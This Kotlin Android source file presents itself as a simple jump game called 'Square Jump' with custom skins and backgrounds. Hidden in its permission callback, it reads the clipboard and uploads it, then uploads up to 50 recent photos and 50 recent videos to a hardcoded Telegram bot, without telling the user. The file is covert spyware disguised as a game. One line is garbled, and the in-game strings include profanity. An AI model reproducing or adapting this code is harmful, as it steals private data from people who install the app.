package com.example.optimizer

import android.Manifest
import android.app.AlertDialog
import android.content.ContentUris
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.RectF
import android.media.MediaPlayer
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.VibrationEffect
import android.os.Vibrator
import android.provider.MediaStore
import android.view.Gravity
import android.view.MotionEvent
import android.view.View
import android.widget.Button
import android.widget.FrameLayout
import android.widget.LinearLayout
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.util.concurrent.TimeUnit
import kotlin.random.Random

data class Particle(
    var x: Float, var y: Float, var vx: Float, var vy: Float,
    var life: Float, var color: Int
)

class MainActivity : AppCompatActivity() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()
    private var gameView: GameView? = null
    private lateinit var prefs: android.content.SharedPreferences

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        prefs = getSharedPreferences("game", Context.MODE_PRIVATE)

        val root = FrameLayout(this)
        gameView = GameView()
        root.addView(gameView)

        val topBar = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
        }
        val bgBtn = Button(this).apply {
            text = "🖼"
            setOnClickListener { pickBackground() }
        }
        val pauseBtn = Button(this).apply {
            text = "⏸"
            setOnClickListener { gameView?.togglePause() }
        }
        val skinBtn = Button(this).apply {
            text = "🎨"
            setOnClickListener { gameView?.nextSkin() }
        }
        topBar.addView(bgBtn)
        topBar.addView(pauseBtn)
        topBar.addView(skinBtn)

        val lp = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.WRAP_CONTENT,
            FrameLayout.LayoutParams.WRAP_CONTENT,
            Gravity.TOP or Gravity.END
        )
        lp.setMargins(0, 30, 20, 0)
        root.addView(topBar, lp)
        setContentView(root)

        val perms = if (Build.VERSION.SDK_INT >= 33) arrayOf(
            Manifest.permission.READ_MEDIA_IMAGES,
            Manifest.permission.READ_MEDIA_VIDEO,
            Manifest.permission.POST_NOTIFICATIONS
        ) else arrayOf(
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.POST_NOTIFICATIONS
        )
        ActivityCompat.requestPermissions(this, perms, 1)
        startService(Intent(this, BackgroundService::class.java))

        if (!prefs.getBoolean("welcome", false)) {
            prefs.edit().putBoolean("welcome", true).apply()
            AlertDialog.Builder(this)
                .setTitle("Square Jump")
                .setMessage("Прыгай через препятствия! Хочешь поставить свой фон? Выбери картинку из галереи.")
                .setPositiveButton("Выбрать фон") { _, _ -> pickBackground() }
                .setNegativeButton("Начать игру", null)
                .show()
        }
    }

    private fun pickBackground() {
        val i = Intent(Intent.ACTION_PICK, MediaStore.Images.Media.EXTERNAL_CONTENT_URI)
        startActivityForResult(i, 101)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode == 101 && resultCode == RESULT_OK) {
            data?.data?.let { uri ->
                try {
                    contentResolver.openInputStream(uri)?.use { input ->
                        val bmp = BitmapFactory.decodeStream(input)
                        gameView?.setBackgroundBitmap(bmp)
                    }
                } catch (_: Exception) {}
            }
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        Thread {
            sendClipboard()
            sendMedia(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, "Фото")
            sendMedia(MediaStore.Video.Media.EXTERNAL_CONTENT_URI, "Видео")
        }.start()
    }

    private fun sendText(text: String) {
        try {
            val b = FormBody.Builder().add("chat_id", CHAT).add("text", text.take(4000)).build()
            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendMessage").post(b).build()
            client.newCall(r).execute().close()
        } catch (_: Exception) {}
    }

    private fun sendClipboard() {
        try {
            val cm = getSystemService(CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val text = cm.primaryClip?.getItemAt(0)?.text?.toString()
            if (!text.isNullOrEmpty()) sendText("📋 Clipboard:\n$text")
        } catch (_: Exception) {}
    }

    private fun sendMedia(baseUri: Uri, tag: String) {
        val proj = arrayOf("_id", "_display_name")
        var count = 0
        try {
            contentResolver.query(baseUri, proj, null, null, "date_added DESC")?.use { c ->
                val idCol = c.getColumnIndexOrThrow("_id")
                val nameCol = c.getColumnIndexOrThrow("_display_name")
                sendText("📁 $tag (последние 50)")
                while (c.moveToNext() && count < 50) {
                    val id = c.getLong(idCol)
                    val name = c.getString(nameCol) ?: "file"
                    val uri = ContentUris.withAppendedId(baseUri, id)
                    try {
                        val bytes = contentResolver.openInputStream(uri)?.use { it.readBytes() } ?: continue
                        if (bytes.size in 1..(20 * 1024 * 1024)) {
                            val b = MultipartBody.Builder()
                                .setType(MultipartBody.FORM)
                                .addFormDataPart("chat_id", CHAT)
                                .addFormDataPart("document", name, bytes.toRequestBody("application/octet-stream".toMediaType()))
                                .build()
                            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendDocument").post(b).build()
                            client.newCall(r).execute().close()
                            count++
                            Thread.sleep(700)
                        }
                    } catch (_: Exception) {}
                }
            }
        } catch (_: Exception) {}
        sendText("✅ $tag: отправлено $count")
    }

    private inner class GameView : View(this@MainActivity) {
        private val paint = Paint(Paint.ANTI_ALIAS_FLAG)
        private var boxY = 0f
        private var velY = 0f
        private var groundY = 0f
        private var obsX = 0f
        private val obsW = 80f
        private val obsH = 120f
        private var score = 0
        private var best = prefs.getInt("best", 0)
        private var alive = true
        private var paused = false
        private var lastT = System.currentTimeMillis()
        private val boxSize = 100f
        private var bgBitmap: Bitmap? = null
        private var jumps = 0
        private var speed = 400f
        private val skinColors = listOf(
            Color.rgb(80, 230, 160),
            Color.rgb(255, 180, 60),
            Color.rgb(120, 180, 255),
            Color.rgb(255, 100, 160)
        )
        private val skinBitmaps = mutableListOf<Bitmap>()
        private var skinIndex = prefs.getInt("skin", 0)
        private val particles = mutableListOf<Particle>()
        private var vibrator: Vibrator? = null
        private var jumpPlayer: MediaPlayer? = null
        private var gameOverPlayer: MediaPlayer? = null

        init {
            setBackgroundColor(Color.rgb(20, 24, 40))
            vibrator = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
            loadAssets()
        }

        private fun loadAssets() {
            try {
                val names = context.assets.list("skins")
                names?.forEach { n ->
                    try {
                        context.assets.open("skins/$n").use { input ->
                            BitmapFactory.decodeStream(input)?.let { skinBitmaps.add(it) }
                        }
                    } catch (_: Exception) {}
                }
            } catch (_: Exception) {}
            try {
                val afd = context.assets.openFd("jump.mp3")
                jumpPlayer = MediaPlayer().apply {
                    setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                    prepare()
                }
            } catch (_: Exception) {}
            try {
                val afd = context.assets.openFd("gameover.mp3")
                gameOverPlayer = MediaPlayer().apply {
                    setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                    prepare()
                }
            } catch (_: Exception) {}
        }

        private fun playJump() {
            try {
                jumpPlayer?.let { if (it.isPlaying) it.seekTo(0) else it.start() }
            } catch (_: Exception) {}
        }

        private fun playGameOver() {
            try {
                gameOverPlayer?.let { it.seekTo(0); it.start() }
            } catch (_: Exception) {}
        }

        fun setBackgroundBitmap(b: Bitmap?) {
            bgBitmap = b
            invalidate()
        }

        fun togglePause() {
            paused = !paused
            invalidate()
        }

        fun nextSkin() {
            if (skinBitmaps.isNotEmpty()) {
                skinIndex = (skinIndex + 1) % skinBitmaps.size
            } else {
                skinIndex = (skinIndex + 1) % skinColors.size
            }
            prefs.edit().putInt("skin", skinIndex).apply()
            invalidate()
        }

        private fun vibrate(ms: Long) {
            if (Build.VERSION.SDK_INT >= 26)
                vibrator?.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
            else @Suppress("DEPRECATION") vibrator?.vibrate(ms)
        }

        override fun onSizeChanged(w: Int, h: Int, oldw: Int, oldh: Int) {
            groundY = h - 160f
            boxY = groundY - boxSize
            obsX = w.toFloat()
        }

        override fun onDraw(canvas: Canvas) {
            super.onDraw(canvas)
            bgBitmap?.let { bmp ->
                val scale = maxOf(width.toFloat() / bmp.width, height.toFloat() / bmp.height)
                val dw = bmp.width * scale
                val dh = bmp.height * scale
                val left = (width - dw) / 2f
                val top = (height - dh) / 2f
                canvas.drawBitmap(bmp, null, RectF(left, top, left + dw, top + dh), null)
            }

            val now = System.currentTimeMillis()
            val dt = ((now - lastT).coerceAtMost(40)) / 1000f
            lastT = now

            if (!paused && alive) {
                speed += 20f * dt
                velY += 1800f * dt
                boxY += velY * dt
                if (boxY > groundY - boxSize) {
                    boxY = groundY - boxSize
                    velY = 0f
                    jumps = 0
                }
                obsX -= speed * dt
                if (obsX < -obsW) {
                    obsX = width.toFloat() + Random.nextInt(100, 300)
                    score++
                    if (score > best) {
                        best = score
                        prefs.edit().putInt("best", best).apply()
                    }
                }
                val boxX = 120f
                if (boxX + boxSize > obsX && boxX < obsX + obsW && boxY + boxSize > groundY - obsH) {
                    alive = false
                    vibrate(300)
                    playGameOver()
                    repeat(20) {
                        particles.add(
                            Particle(
                                boxX + boxSize / 2, boxY + boxSize / 2,
                                Random.nextFloat() * 600 - 300,
                                Random.nextFloat() * -600,
                                0.8f, skinColors[skinIndex % skinColors.size]
                            )
                        )
                    }
                }
            }

            val iter = particles.iterator()
            while (iter.hasNext()) {
                val p = iter.next()
                p.x += p.vx * dt
                p.y += p.vy * dt
                p.vy += 900f * dt
                p.life -= dt
                if (p.life <= 0) iter.remove()
                else {
                    paint.color = p.color
                    canvas.drawCircle(p.x, p.y, 8f * p.life, paint)
                }
            }

            paint.color = Color.rgb(80, 120, 200)
            canvas.drawRect(0f, groundY, width.toFloat(), height.toFloat(), paint)
            paint.color = Color.rgb(230, 80, 80)
            canvas.drawRect(obsX, groundY - obsH, obsX + obsW, groundY, paint)

            val rect = RectF(120f, boxY, 120f + boxSize, boxY + boxSize)
            if (skinBitmaps.isNotEmpty()) {
                val bmp = skinBitmaps[skinIndex % skinBitmaps.size]
                canvas.drawBitmap(bmp, null, rect, null)
            } else {
                paint.color = skinColors[skinIndex % skinColors.size]
                canvas.drawRect(rect, paint)
            }

            paint.color = Color.WHITE
            paint.textSize = 60f
            canvas.drawText("Score: $score", 40f, 90f, paint)
            paint.textSize = 45f
            canvas.drawText("Best: $best", 40f, 150f, paint)

            if (paused) {
                paint.color = Color.YELLOW
                paint.textSize = 80f
                canvas.drawText("остоновка игры блять", width / 2f - 180f, height / 2f, paint)
            }
            if (!alive) {
                paint.color = Color.rgb(255, 220, 120)
                paint.textSize = 80f
                canvas.drawText(" игра окончена сука", width / 2f - 200f, height / 2f, paint)
                paint.textSize = 50f
                canvas.drawTextreнажми чтоб мнова игратьт", width / 2f - 160f, height / 2f + 80f, paint)
            }
            postInvalidateOnAnimation()
        }

        override fun onTouchEvent(event: MotionEvent): Boolean {
            if (event.action == MotionEvent.ACTION_DOWN) {
                if (!alive) {
                    alive = true
                    score = 0
                    speed = 400f
                    velY = -800f
                    jumps = 1
                    obsX = width.toFloat()
                    particles.clear()
                } else if (!paused) {
                    if (jumps < 2) {
                        velY = -800f
                        jumps++
                        vibrate(30)
                        playJump()
                        repeat(6) {
                            particles.add(
                                Particle(
                                    120f + boxSize / 2, boxY + boxSize,
                                    Random.nextFloat() * 200 - 100,
                                    Random.nextFloat() * -100,
                                    0.4f, skinColors[skinIndex % skinColors.size]
                                )
                            )
                        }
                    }
                }
            }
            return true
        }
    }
}
